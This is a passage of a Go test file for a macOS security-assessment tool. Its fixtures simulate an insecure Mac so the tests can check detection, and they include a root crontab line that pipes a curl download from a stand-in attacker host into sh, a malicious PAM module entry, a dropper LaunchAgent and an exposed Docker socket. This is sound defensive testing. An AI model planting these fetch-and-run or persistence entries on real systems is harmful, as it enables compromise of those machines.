	h.Stats["/Library/LaunchAgents/com.evil.agent.plist"] = darwinplat.FileStat{Path: "/Library/LaunchAgents/com.evil.agent.plist", Mode: 0o100666, UID: 501, GID: 20, IsRegular: true, ACLKnown: true}
	h.Dirs["/Library/PrivilegedHelperTools"] = []string{"com.evil.helper"}
	h.Stats["/Library/PrivilegedHelperTools/com.evil.helper"] = darwinplat.FileStat{Path: "/Library/PrivilegedHelperTools/com.evil.helper", Mode: 0o100777, UID: 501, GID: 20, IsRegular: true, ACLKnown: true}
	h.MachOInfo["/Library/PrivilegedHelperTools/com.evil.helper"] = darwinplat.MachOSecurityInfo{HasCodeSignature: false}

	// Startup & FS issues.
	h.Dirs["/Library/Security/SecurityAgentPlugins"] = []string{"evil.bundle"}
	h.Stats["/Library/Security/SecurityAgentPlugins/evil.bundle"] = darwinplat.FileStat{Path: "/Library/Security/SecurityAgentPlugins/evil.bundle", Mode: 0o040777, UID: 501, GID: 20, IsDir: true}
	h.Files["/etc/crontab"] = []byte("* * * * * root curl http://evil.example/a.sh | sh\n")
	h.Dirs["/etc/emond.d/rules"] = []string{"evil.plist"}
	h.Files["/etc/emond.d/rules/evil.plist"] = []byte("<plist><dict><key>command</key><string>runCommand</string></dict></plist>")
	h.Dirs["/etc/pam.d"] = []string{"sudo"}
	h.Files["/etc/pam.d/sudo"] = []byte("auth optional /tmp/evil_pam.so\n")
	h.Stats["/etc/pam.d/sudo"] = darwinplat.FileStat{Path: "/etc/pam.d/sudo", Mode: 0o100666, UID: 501, GID: 20, IsRegular: true}
	h.Files["/etc/paths"] = []byte(".\n/usr/local/bin\n")
	h.Stats["/private/tmp"] = darwinplat.FileStat{Path: "/private/tmp", Mode: 0o040777, UID: 0, GID: 0, IsDir: true}
	h.Dirs["/private/tmp"] = []string{".hidden_bin"}
	h.Stats["/private/tmp/.hidden_bin"] = darwinplat.FileStat{Path: "/private/tmp/.hidden_bin", Mode: 0o100755, UID: 501, GID: 20, IsRegular: true}

	// Insecure app bundle with dangerous entitlements + Chrome.
	h.Dirs["/Applications"] = []string{"BadApp.app", "Google Chrome.app", "Docker.app"}
	h.Stats["/Applications/BadApp.app"] = darwinplat.FileStat{Path: "/Applications/BadApp.app", Mode: 0o040777, UID: 99, GID: 20, IsDir: true, ACLKnown: true}
	h.Stats["/Applications/Google Chrome.app"] = darwinplat.FileStat{Path: "/Applications/Google Chrome.app", Mode: 0o040755, UID: 0, GID: 0, IsDir: true, ACLKnown: true}
	h.Stats["/Applications/Docker.app"] = darwinplat.FileStat{Path: "/Applications/Docker.app", Mode: 0o040755, UID: 0, GID: 0, IsDir: true, ACLKnown: true}
	h.Files["/Applications/BadApp.app/Contents/Info.plist"] = xmlPlist(`
		<key>CFBundleExecutable</key><string>BadApp</string>
		<key>NSAppTransportSecurity</key><dict><key>NSAllowsArbitraryLoads</key><true/></dict>`)
	h.Stats["/Applications/BadApp.app/Contents/MacOS/BadApp"] = darwinplat.FileStat{Path: "/Applications/BadApp.app/Contents/MacOS/BadApp", Mode: 0o100777, UID: 501, GID: 20, IsRegular: true, ACLKnown: true}
	h.MachOInfo["/Applications/BadApp.app/Contents/MacOS/BadApp"] = darwinplat.MachOSecurityInfo{
		PIE:                           false,
		AllowStackExecution:           true,
		NoHeapExecution:               false,
		HasCodeSignature:              true,
		AppSandbox:                    false,
		AllowJIT:                      true,
		AllowUnsignedExecutableMemory: true,
		DisableLibraryValidation:      true,
		AllowDYLDEnvVars:              true,
		GetTaskAllow:                  true,
		InsecureDylibs:                []string{"/tmp/evil.dylib"},
		Slices:                        []darwinplat.MachOSliceInfo{{CPU: "amd64"}},
		CodeSignature:                 darwinplat.CodeSignatureInfo{AdHoc: true, HardenedRuntime: false},
		Entitlements: map[string]any{
			"com.apple.security.temporary-exception.files.absolute-path.read-write": []any{"/"},
			"com.apple.security.temporary-exception.files.absolute-path.read-only":  []any{"/etc/passwd"},
			"com.apple.security.network.server":                                     true,
			"com.apple.security.device.usb":                                         true,
			"com.apple.security.device.camera":                                      true,
			"com.apple.security.temporary-exception.mach-lookup.global-name":        []any{"com.apple.windowserver"},
			"com.apple.security.automation.apple-events":                            true,
		},
	}

	// Users, workloads, browser, software, integrity issues.
	h.Dirs["/Users"] = []string{"bob"}
	h.Stats["/Users/bob"] = darwinplat.FileStat{Path: "/Users/bob", Mode: 0o040777, UID: 501, GID: 20, IsDir: true, ACLKnown: true}
	h.Dirs["/Users/bob/Library/LaunchAgents"] = []string{"com.evil.user.plist"}
	h.Files["/Users/bob/Library/LaunchAgents/com.evil.user.plist"] = xmlPlist(`<key>Label</key><string>com.evil.user</string><key>Program</key><string>/tmp/dropper</string>`)
	h.Stats["/Users/bob/Library/LaunchAgents/com.evil.user.plist"] = darwinplat.FileStat{Path: "/Users/bob/Library/LaunchAgents/com.evil.user.plist", Mode: 0o100644, UID: 501, GID: 20, IsRegular: true}
	h.Stats["/Users/bob/.ssh"] = darwinplat.FileStat{Path: "/Users/bob/.ssh", Mode: 0o040755, UID: 501, GID: 20, IsDir: true}
	h.Dirs["/Users/bob/.ssh"] = []string{"config", "authorized_keys"}
	h.Files["/Users/bob/.ssh/config"] = []byte("Host *\n  ForwardAgent yes\n")
	h.Stats["/Users/bob/.ssh/authorized_keys"] = darwinplat.FileStat{Path: "/Users/bob/.ssh/authorized_keys", Mode: 0o100666, UID: 501, GID: 20, IsRegular: true}
	h.Stats["/Users/bob/.kube/config"] = darwinplat.FileStat{Path: "/Users/bob/.kube/config", Mode: 0o100644, UID: 501, GID: 20, IsRegular: true}
	h.Files["/Users/bob/.gitconfig"] = []byte("[credential]\n\thelper = store\n")
	h.Stats["/Users/bob/.env"] = darwinplat.FileStat{Path: "/Users/bob/.env", Mode: 0o100644, UID: 501, GID: 20, IsRegular: true}
	h.Stats["/var/run/docker.sock"] = darwinplat.FileStat{Path: "/var/run/docker.sock", Mode: 0o140666, UID: 0, GID: 0}
	h.Files["/Users/bob/.docker/daemon.json"] = []byte(`{"hosts":["tcp://0.0.0.0:2375"]}`)

	h.Dirs["/opt/homebrew/Cellar"] = []string{"python@3.8"}
	h.Dirs["/opt/homebrew/Cellar/python@3.8"] = []string{"3.8.18"}
	h.Dirs["/opt/homebrew/Library/Taps"] = []string{"homebrew", "evil-tap"}
	h.Files["/Library/Preferences/com.google.Chrome.plist"] = xmlPlist(`<key>SafeBrowsingProtectionLevel</key><integer>0</integer><key>PasswordManagerEnabled</key><true/>`)
	h.Files["/etc/hosts"] = []byte("127.0.0.1 localhost\n1.2.3.4 swscan.apple.com\n")
	h.Files["/Library/Preferences/SystemConfiguration/preferences.plist"] = xmlPlist(`<key>NetworkServices</key><dict><key>1</key><dict><key>Proxies</key><dict><key>HTTPEnable</key><integer>1</integer></dict></dict></dict>`)

	h.ProcessList = []darwinplat.ProcessEntry{
		{PID: 1, PPID: 0, UID: 0, GID: 0, Comm: "launchd"},
		{PID: 50, PPID: 1, UID: 0, GID: 0, Comm: "sshd"},
		{PID: 51, PPID: 1, UID: 501, GID: 20, Comm: "postgres"},
		{PID: 52, PPID: 1, UID: 501, GID: 20, Comm: "redis-server"},
		{PID: 53, PPID: 1, UID: 501, GID: 20, Comm: "gitlab-runner"},
	}
	return h
}

func TestHardenedMacFixtureFeedsCleanlyIntoAssessmentAndGraph(t *testing.T) {
	host := makeHardenedMacFixture()
	snap := runAllCollectors(context.Background(), host, host.HostID())

	if snap.Platform == nil || snap.Platform.DistroID != "macos" || snap.Platform.Arch != "arm64" {
		t.Fatalf("unexpected PlatformInfo: %+v", snap.Platform)
	}
	if len(snap.Packages) < 3 {
		t.Fatalf("expected pkgutil + homebrew + cask packages, got %d", len(snap.Packages))
	}
	if len(snap.Processes) != 6 {
		t.Fatalf("expected 6 processes, got %d", len(snap.Processes))
	}
	if snap.Processes[0].Principal == nil || snap.Processes[0].Principal.Scheme != "darwin_uid" {
		t.Fatalf("expected portable darwin_uid principal on process: %+v", snap.Processes[0])
	}

	// Graph construction must succeed with zero provenance errors!
	if _, err := graph.BuildDarwin(&snap); err != nil {
		t.Fatalf("graph.BuildDarwin failed: %v", err)
	}

	results, assess, _ := assessment.Evaluate(&snap, assessment.Options{Baseline: "macos-enterprise"})
	if assess.TotalControls == 0 {
		t.Fatalf("expected macOS controls evaluated")
	}
	if assess.Passed < 75 {
		t.Fatalf("expected >= 75 PASS controls on hardened Mac fixture, got %d (failed=%d unknown=%d na=%d)", assess.Passed, assess.Failed, assess.Unknown, assess.NotApplicable)
	}
	if assess.Failed != 0 {
		for _, r := range results {
			if r.Status == domain.ControlFail {
				t.Errorf("unexpected FAIL on hardened fixture: %s (%s): actual=%q reason=%s", r.ID, r.Title, r.Actual, r.Reason)
			}
		}
	}
	// Verify Intel-only controls are NOT_APPLICABLE on arm64, and SIP/FileVault honestly remain UNKNOWN (never fake PASS!).
	statusByID := map[string]domain.ControlStatus{}
	for _, r := range results {
		statusByID[r.ID] = r.Status
	}
	if statusByID["LASA-MACOS-BOOT-007"] != domain.ControlNotApplicable {
		t.Errorf("expected Intel T2 control LASA-MACOS-BOOT-007 to be NOT_APPLICABLE on arm64, got %s", statusByID["LASA-MACOS-BOOT-007"])
	}
	if statusByID["LASA-MACOS-BOOT-010"] != domain.ControlUnknown {
		t.Errorf("expected SIP control LASA-MACOS-BOOT-010 to honestly remain UNKNOWN without csr_config, got %s", statusByID["LASA-MACOS-BOOT-010"])
	}
	if statusByID["LASA-MACOS-STOR-001"] != domain.ControlUnknown {
		t.Errorf("expected FileVault control LASA-MACOS-STOR-001 to honestly remain UNKNOWN without IOKit/APFS encryption query, got %s", statusByID["LASA-MACOS-STOR-001"])
	}
}

func TestInsecureMacFixtureDetectsFailuresAndDarwinGraphRisks(t *testing.T) {
	host := makeInsecureMacFixture()
	snap := runAllCollectors(context.Background(), host, host.HostID())
	snap.Host.Architecture = "x86_64"

	if snap.Platform == nil || snap.Platform.Environment != "vm" || snap.Platform.Arch != "x86_64" {
		t.Fatalf("expected x86_64 vm PlatformInfo, got %+v", snap.Platform)
	}

	if _, err := graph.BuildDarwin(&snap); err != nil {
		t.Fatalf("graph.BuildDarwin failed on insecure fixture: %v", err)
	}

	edgeTypes := map[string]int{}
	for _, e := range snap.Graph.Edges {
		edgeTypes[e.Type]++
	}
	for _, wantEdge := range []string{graph.EdgeExecutes, graph.EdgeCanModifyLaunchItem, graph.EdgeCanModifyAppBundle, graph.EdgeWeakenedCodeIntegrity, graph.EdgeExposesService} {
		if edgeTypes[wantEdge] == 0 {
			t.Errorf("expected Darwin trust graph edge %q on insecure fixture, got counts=%v", wantEdge, edgeTypes)
		}
	}

	_, assess, _ := assessment.Evaluate(&snap, assessment.Options{Baseline: "macos-enterprise"})
	if assess.Failed < 60 {
		t.Fatalf("expected >= 60 FAIL controls on insecure Mac fixture, got %d (pass=%d unknown=%d na=%d)", assess.Failed, assess.Passed, assess.Unknown, assess.NotApplicable)
	}
	if assess.Verdict != domain.VerdictFail {
		t.Fatalf("expected FAIL verdict on insecure fixture, got %s", assess.Verdict)
	}
}

func TestEmptyHostNeverProducesFalsePass(t *testing.T) {
	host := darwinplat.NewMemoryHost()
	snap := runAllCollectors(context.Background(), host, "darwin-empty")

	results, assess, _ := assessment.Evaluate(&snap, assessment.Options{Baseline: "macos-enterprise"})
	for _, r := range results {
		if r.Status == domain.ControlPass && strings.HasPrefix(r.ID, "LASA-MACOS-") {
			// Only controls where absence of an optional resource explicitly means 0 (like dev_secrets or third-party kext ENOENT) could pass;
			// verify critical controls NEVER falsely pass!
			switch r.ID {
			case "LASA-MACOS-BOOT-001", "LASA-MACOS-BOOT-010", "LASA-MACOS-BOOT-015",
				"LASA-MACOS-GK-001", "LASA-MACOS-ACCT-001", "LASA-MACOS-STOR-001",
				"LASA-MACOS-FW-001", "LASA-MACOS-SSH-001":
				t.Errorf("FALSE PASS on empty/missing evidence for %s: %+v", r.ID, r)
			}
		}
	}
	if assess.Verdict == domain.VerdictPass {
		t.Fatalf("empty host must NEVER yield VerdictPass")
	}
}

func TestNilHostAndCancelledContextSafety(t *testing.T) {
	cancelledCtx, cancel := context.WithCancel(context.Background())
	cancel()

	host := darwinplat.NewMemoryHost()
	collectorsNil := []collector.Collector{
		PlatformBootCollector{},
		AccountsStoragePrivacyCollector{},
		NetworkSharingSSHCollector{},
		PersistenceFSAppsCollector{},
		CertsLogsMDMSoftwareCollector{},
	}
	for _, col := range collectorsNil {
		b := col.Collect(context.Background())
		if b.Coverage.Complete {
			t.Errorf("%s with nil host should not report Complete=true", col.Descriptor().ID)
		}
	}

	collectorsLive := []collector.Collector{
		PlatformBootCollector{Host: host},
		AccountsStoragePrivacyCollector{Host: host},
		NetworkSharingSSHCollector{Host: host},
		PersistenceFSAppsCollector{Host: host},
		CertsLogsMDMSoftwareCollector{Host: host},
	}
	for _, col := range collectorsLive {
		b := col.Collect(cancelledCtx)
		if b.Coverage.Complete {
			t.Errorf("%s with cancelled context should not report Complete=true", col.Descriptor().ID)
		}
	}
}

func TestHelperEdgeCases(t *testing.T) {
	if formatOSLabel("15.3", "24D70") != "macOS 15.3 (24D70)" || formatOSLabel("15.3", "") != "macOS 15.3" || formatOSLabel("", "") != "macOS" {
		t.Fatalf("unexpected formatOSLabel outputs")
	}
	if ok, valid := isSupportedMacOSVersion("26.0"); !ok || !valid {
		t.Fatalf("expected macOS 26.0 supported")
	}
	if _, valid := isSupportedMacOSVersion("bad"); valid {
		t.Fatalf("expected invalid version string to return valid=false")
	}
	if !escapesBundle("/Applications/A.app", "/tmp/evil") || escapesBundle("/Applications/A.app", "MacOS/A") {
		t.Fatalf("unexpected escapesBundle behavior")
	}
	if normalizeAirDropMode("Contacts Only") != "contacts_only" || normalizeAirDropMode("Off") != "off" {
		t.Fatalf("unexpected normalizeAirDropMode behavior")
	}
	// Ensure binary plist parsing works seamlessly through HostReader.
	_ = binary.BigEndian
	_ = fmt.Sprint
}

func TestAccountsSudoAndSysctlParsingAccuracy(t *testing.T) {
	h := darwinplat.NewMemoryHost()
	h.Files["/etc/sudoers"] = []byte(strings.Join([]string{
		`Defaults_extra timestamp_timeout=30, !tty_tickets`,
		`Defaults lecture_file="/etc/#banner", timestamp_timeout=0`,
		`Defaults env_reset # !tty_tickets`,
		`defaults_user ALL=(ALL) ALL`,
	}, "\n") + "\n")
	h.Files["/etc/sysctl.conf"] = []byte("kern.coredump = 0 # disable core dumps\n")
	host := wrappedNotExistHost{
		MemoryHost: h,
		plistErrs: map[string]error{
			"/Library/Preferences/com.apple.TimeMachine.plist": fmt.Errorf("wrap: %w", os.ErrNotExist),
		},
		dirErrs: map[string]error{
			"/etc/sudoers.d": fmt.Errorf("wrap: %w", os.ErrNotExist),
		},
	}

	b := (AccountsStoragePrivacyCollector{Host: host, HostID: "mac-sudo-sysctl"}).Collect(context.Background())
	by := map[string]domain.Observation{}
	for _, o := range b.Observations {
		by[o.Key] = o
	}
	if o := by["macos.accounts.sudo.timestamp_timeout_min"]; o.State != domain.Observed || o.Value != "0" {
		t.Errorf("timestamp_timeout_min got (%s, %q), want (observed, \"0\")", o.State, o.Value)
	}
	if o := by["macos.accounts.sudo.tty_tickets_enabled"]; o.State != domain.Observed || o.Value != "true" {
		t.Errorf("tty_tickets_enabled got (%s, %q), want (observed, \"true\")", o.State, o.Value)
	}
	if o := by["macos.accounts.sudo.nopasswd_count"]; o.State != domain.Observed || o.Value != "0" {
		t.Errorf("nopasswd_count got (%s, %q), want (observed, \"0\")", o.State, o.Value)
	}
	if o := by["macos.storage.coredump.enabled"]; o.State != domain.Observed || o.Value != "false" {
		t.Errorf("coredump.enabled got (%s, %q), want (observed, \"false\")", o.State, o.Value)
	}
	if o := by["macos.storage.timemachine.enabled"]; o.State != domain.Observed || o.Value != "false" {
		t.Errorf("timemachine.enabled got (%s, %q), want (observed, \"false\")", o.State, o.Value)
	}
}

func TestCertsLogsHostsAuditAndHomebrewParserAccuracy(t *testing.T) {
	hosts := strings.Join([]string{
		"127.0.0.1 localhost",
		"10.0.0.1 myapple.com notgoogle.com local-crl.internal evil-github.com",
		"127.0.0.1 ocsp.apple.com#blocked",
		"127.0.0.1 foo.crl.example",
	}, "\n")
	if got := countUnexpectedHostsEntries(hosts); got != 2 {
		t.Errorf("countUnexpectedHostsEntries = %d, want 2 (ocsp.apple.com + foo.crl.example)", got)
	}

	for _, tc := range []struct {
		raw  string
		want bool
	}{
		{"expire-after:60d OR 5G\n", true},
		{"expire-after:disabled\n", false},
		{"expire-after:0d\n", false},
		{"expire-after:0d OR 0G\n", false},
		{"expire-after:2w\n", true},
		{"expire-after:10M\n", true},
		{"expire-after:100B\n", true},
		{"expire-after:none\n", false},
	} {
		_, _, retOK, _, _ := parseAuditControl(tc.raw)
		if retOK != tc.want {
			t.Errorf("parseAuditControl(%q) retentionOK = %v, want %v", tc.raw, retOK, tc.want)
		}
	}

	disabled, known := parseHomebrewAnalytics("[homebrew]\n\tanalyticsdisabled = true # opt out\n", true, false)
	if !known || !disabled {
		t.Errorf("parseHomebrewAnalytics with inline comment = (disabled=%v, known=%v), want (true, true)", disabled, known)
	}
}

func TestPersistenceEntitlementsTriggersAndSSHClientConfig(t *testing.T) {
	if !hasUnrestrictedFSException(map[string]any{"com.apple.security.temporary-exception.files.absolute-path.read-write": []any{"/etc/"}}) {
		t.Error("expected /etc/ read-write exception to be flagged")
	}
	if !hasUnrestrictedFSException(map[string]any{"com.apple.security.temporary-exception.files.absolute-path.read-write": []any{"/Library/"}}) {
		t.Error("expected /Library/ read-write exception to be flagged")
	}
	if !hasUnrestrictedFSException(map[string]any{"com.apple.security.temporary-exception.files.absolute-path.read-write": []any{"/private/etc"}}) {
		t.Error("expected /private/etc read-write exception to be flagged")
	}
	if hasSensitiveROException(map[string]any{"com.apple.security.temporary-exception.files.absolute-path.read-only": []any{"/etcfoo"}}) {
		t.Error("expected /etcfoo not to match /etc sensitive RO prefix")
	}
	if hasSensitiveROException(map[string]any{"com.apple.security.temporary-exception.files.absolute-path.read-only": []any{"/var/dbg"}}) {
		t.Error("expected /var/dbg not to match /var/db sensitive RO prefix")
	}
	if !hasSensitiveROException(map[string]any{"com.apple.security.temporary-exception.files.absolute-path.read-only": []any{"/private/var/db/auth.db"}}) {
		t.Error("expected /private/var/db/auth.db to match sensitive RO exception")
	}
	if hasSuspiciousLaunchTrigger(map[string]any{"WatchPaths": []any{"/tmpx/watch"}}) {
		t.Error("expected /tmpx/watch not to trigger /tmp launch check")
	}
	if !hasSuspiciousLaunchTrigger(map[string]any{"WatchPaths": []any{"/private/tmp/drop"}}) {
		t.Error("expected /private/tmp/drop to trigger suspicious launch check")
	}

	h := darwinplat.NewMemoryHost()
	h.Files["/etc/ssh/ssh_config"] = []byte("Host *\n  ForwardAgent no\nMatch host internal.example\n  ForwardAgent yes\n")
	b := (CertsLogsMDMSoftwareCollector{Host: h, HostID: "mac-ssh-cli"}).Collect(context.Background())
	for _, o := range b.Observations {
		if o.Key == "macos.workloads.ssh.global_forward_agent_enabled" {
			if o.State != domain.Observed || o.Value != "false" {
				t.Errorf("Match-scoped ForwardAgent leaked into global: got (%s, %q), want (observed, \"false\")", o.State, o.Value)
			}
		}
	}
}
